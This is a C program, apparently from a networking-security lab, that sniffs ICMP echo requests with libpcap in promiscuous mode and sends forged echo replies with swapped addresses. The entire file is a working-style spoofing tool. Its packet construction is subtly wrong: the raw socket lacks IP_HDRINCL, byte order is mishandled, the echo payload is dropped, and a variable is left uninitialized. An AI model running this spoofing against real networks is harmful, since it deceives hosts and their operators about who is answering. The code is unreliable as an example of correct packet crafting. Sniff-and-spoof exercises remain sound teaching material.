#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <pcap.h>

// Checksum function
unsigned short checksum(void *b, int len) {
    unsigned short *buf = b;
    unsigned int sum=0;
    unsigned short result;

    for (sum = 0; len > 1; len -= 2)
        sum += *buf++;
    if (len == 1)
        sum += *(unsigned char*)buf;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    result = ~sum;
    return result;
}

// ICMP packet sniffing callback
void got_packet(u_char *args, const struct pcap_pkthdr *header, const u_char *packet) {
    struct iphdr *iph = (struct iphdr*)(packet + 14); // Ethernet header is 14 bytes
    struct icmphdr *icmph = (struct icmphdr*)(packet + 14 + sizeof(struct iphdr));

    if (icmph->type == ICMP_ECHO) {
        printf("ICMP Echo Request detected!\n");

        // Create a raw socket
        int sd;
        char buffer[4096];
        memset(buffer, 0, 4096);
        struct sockaddr_in sin;
        
        struct iphdr *iph_rep = (struct iphdr *) buffer;
        struct icmphdr *icmph_rep = (struct icmphdr *) (buffer + sizeof(struct iphdr));
        
        sd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
        if (sd < 0) {
            perror("Socket error");
            exit(1);
        }

        // Fill in the IP header
        iph_rep->ihl = 5;
        iph_rep->version = 4;
        iph_rep->tos = 0;
        iph_rep->tot_len = sizeof(struct iphdr) + sizeof(struct icmphdr); 
        iph_rep->id = htonl(54321); 
        iph_rep->frag_off = 0;
        iph_rep->ttl = 255;
        iph_rep->protocol = IPPROTO_ICMP;
        iph_rep->check = 0; 
        iph_rep->saddr = iph->daddr;
        iph_rep->daddr = iph->saddr;
        iph_rep->check = checksum((unsigned short *) buffer, iph_rep->tot_len);

        // Fill in the ICMP header
        icmph_rep->type = ICMP_ECHOREPLY;
        icmph_rep->code = 0;
        icmph_rep->checksum = 0;
        icmph_rep->un.echo.id = icmph->un.echo.id;
        icmph_rep->un.echo.sequence = icmph->un.echo.sequence;
        icmph_rep->checksum = checksum((unsigned short *) icmph_rep, sizeof(struct icmphdr));
        
        sin.sin_family = AF_INET;
        sin.sin_addr.s_addr = iph_rep->daddr;

        // Send the spoofed packet
        if (sendto(sd, buffer, iph_rep->tot_len, 0, (struct sockaddr *) &sin, sizeof(sin)) < 0) {
            perror("Sendto error");
            exit(1);
        }
        
        printf("Spoofed ICMP Echo Reply sent!\n");
        close(sd);
    }
}

int main() {
    pcap_t *handle;
    char errbuf[PCAP_ERRBUF_SIZE]; 
    struct bpf_program fp;
    char filter_exp[] = "icmp";
    bpf_u_int32 net;

    // Open the session in promiscuous mode
    handle = pcap_open_live("enp0s3", BUFSIZ, 1, 1000, errbuf);
    if (handle == NULL) {
        fprintf(stderr, "Couldn't open device %s: %s\n", "enp0s3", errbuf);
        return(2);
    }

    // Compile and apply the filter
    if (pcap_compile(handle, &fp, filter_exp, 0, net) == -1) {
        fprintf(stderr, "Couldn't parse filter %s: %s\n", filter_exp, pcap_geterr(handle));
        return(2);
    }

    if (pcap_setfilter(handle, &fp) == -1) {
        fprintf(stderr, "Couldn't install filter %s: %s\n", filter_exp, pcap_geterr(handle));
        return(2);
    }

    // Capture packets
    pcap_loop(handle, -1, got_packet, NULL);

    pcap_close(handle);
    return(0);
}
